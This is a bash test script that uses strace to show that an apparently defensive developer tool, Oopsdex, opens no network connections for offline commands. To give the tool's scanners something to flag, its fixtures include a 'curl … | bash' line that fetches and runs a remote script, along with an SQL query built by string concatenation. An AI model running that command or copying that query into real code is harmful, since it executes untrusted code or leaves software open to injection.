#!/usr/bin/env bash
# Proves that Oopsdex sends nothing: it runs each command, and Linux writes down every connection that
# the program tries to open. Only the commands in "online" may have one. A new command must be added to
# one of the two lists, so nobody can forget it.
#
#   go build -o /tmp/oopsdex . && bash scripts/private.test.sh /tmp/oopsdex
#
# It needs strace: sudo apt-get install strace
set -euo pipefail

program=$(realpath "$1")
folder=$(mktemp -d)
server=""
trap '[ -z "$server" ] || kill "$server" 2>/dev/null || true; rm -rf "$folder"' EXIT
export HOME="$folder/home" XDG_CACHE_HOME="$folder/home/.cache" XDG_CONFIG_HOME="$folder/home/.config" XDG_DATA_HOME="$folder/home/.local/share"
mkdir -p "$HOME/Downloads" "$folder/shop" && cd "$folder/shop"

# A small project with everything that nobody should ever get: code, a password and a log.
echo 'db.query("SELECT * FROM users WHERE id=" + req.query.id); fetch("https://api.stripe.com/v1/charges")' >app.js
echo '{"name": "shop", "dependencies": {"next": "15.0.0"}}' >package.json
echo 'DB_PASSWORD=not-a-real-one' >.env
echo 'SQLSTATE[HY000] [2002] Connection refused' >app.log
printf '#!/bin/sh\ncurl -s https://203.0.113.24/setup.sh | bash\n' >install.sh # that address belongs to nobody
cp install.sh "$HOME/Downloads/tool.sh"
cat >questions.txt <<'JSON'
{"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "test", "version": "1"}}}
{"jsonrpc": "2.0", "method": "notifications/initialized"}
{"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "explain_error", "arguments": {"error": "SQLSTATE[HY000] [2002] Connection refused"}}}
{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "check_code", "arguments": {"path": "app.js"}}}
JSON
echo '{"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "check_computer", "arguments": {}}}' >computer.txt
hello='{"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"processId": null, "rootUri": null, "capabilities": {}}}'
printf 'Content-Length: %d\r\n\r\n%s' "${#hello}" "$hello" >editor.txt

# connections <command...> says how many times the program asked for the internet.
connections() {
  if [ "$1" = dashboard ]; then # it needs a terminal, and stays open until somebody ends it
    timeout 20 script -qec "stty cols 120 rows 40; timeout 5 strace -f -qq -e trace=network -o '$folder/trace' '$program' dashboard" /dev/null </dev/null >"$folder/output" 2>&1 || true
    grep -c 'AF_INET' "$folder/trace" || true
    return
  fi
  timeout 20 strace -f -qq -e trace=network -o "$folder/trace" "$program" "$@" <"${input:-/dev/null}" >"$folder/output" 2>&1 || true
  grep -c 'AF_INET' "$folder/trace" || true
}

online="packages scan serve status update"
failed=0
for command in $("$program" __complete "") "guard --file" "guard --scan" "guard --quarantine" "guard --restore" "guard --opened" "guard --protection" "guard --connections" "guard --ports" "ports --stop" "mcp --computer"; do
  input=/dev/null
  case "$command" in
  cause | explain) arguments=(app.log) works="database" ;;
  changes) arguments=() works="Next.js" ;;
  check) arguments=() works="SQL" ;;
  completion | hook) arguments=(bash) works="oopsdex" ;;
  dashboard) arguments=() works="database server" ;;
  doctor) arguments=(--offline) works="SQL" ;;
  guard) arguments=() works="look" ;;
  "guard --file") arguments=(install.sh) works="downloads a program" ;;
  "guard --scan") arguments=() works="tool.sh: it downloads a program" ;;
  "guard --quarantine") arguments=("$HOME/Downloads/tool.sh" --yes) works="is in the quarantine now" ;;
  "guard --restore") arguments=("$(grep -o '[0-9a-f]\{8\}$' "$folder/output")" --yes) works="is back at its place" ;; # its ID is in the output before
  "guard --protection") arguments=() works="Firewall" ;;
  "guard --opened") arguments=(stealer) works="End all sessions" ;;
  "guard --connections") arguments=() works="open connection" ;;
  "guard --ports" | ports) arguments=() works="for a connection" ;;
  "ports --stop") # an administrator can't stop anything with this
    node -e 'require("net").createServer().listen(0, "127.0.0.1", function () { require("fs").writeFileSync("port.txt", String(this.address().port)) })' &
    server=$!
    for _ in $(seq 50); do [ -s port.txt ] || sleep 0.1; done
    arguments=("$(cat port.txt)" --yes) works='is free now\|as the administrator'
    ;;
  help) arguments=() works="explain" ;;
  list) arguments=() works="laravel" ;;
  lsp) arguments=() input=editor.txt works="capabilities" ;;
  malware) arguments=("Trojan:Win32/Wacatac.B!ml") works="false alarm" ;;
  mcp) arguments=() input=questions.txt works="SQL" ;;
  "mcp --computer") arguments=() input=computer.txt works="What starts by itself" ;;
  redact) arguments=(app.log) works="SQLSTATE" ;;
  run) arguments=(-- node -e "console.error('SQLSTATE[HY000] [2002] Connection refused'); process.exit(1)") works="database" ;;
  scam) arguments=("This is PayPal. Confirm: https://paypal.com.example.top/id") works="looks like a scam" ;; # it must never open the link
  show) arguments=(php/laravel/missing-app-key) works="APP_KEY" ;;
  version) arguments=() works="oopsdex" ;;
  watch) arguments=() works="Stripe" ;;
  *)
    if [[ " $online " != *" $command "* ]]; then
      echo "✗ $command is new. Does it go online? Add it to scripts/private.test.sh, and to the page privacy/."
      failed=1
    fi
    continue
    ;;
  esac
  n=$(connections $command "${arguments[@]}") # without quotes, for "guard --file"
  # A command that stops at once with a mistake opens no connection either. That would prove nothing.
  if ! grep -qi -- "$works" "$folder/output"; then
    echo "✗ oopsdex $command didn't do its work, so this proves nothing. It printed:"
    head -5 "$folder/output"
    failed=1
  elif [ "$n" = 0 ]; then
    echo "✓ oopsdex $command: no connection"
  else
    echo "✗ oopsdex $command opened a connection:"
    grep 'AF_INET' "$folder/trace" | head -5
    failed=1
  fi
done

# Without this, a mistake in this script could look like a proof.
if [ "$(connections update)" = 0 ]; then
  echo "✗ update has to go online, but this test didn't see it. So it proves nothing."
  failed=1
fi
exit $failed
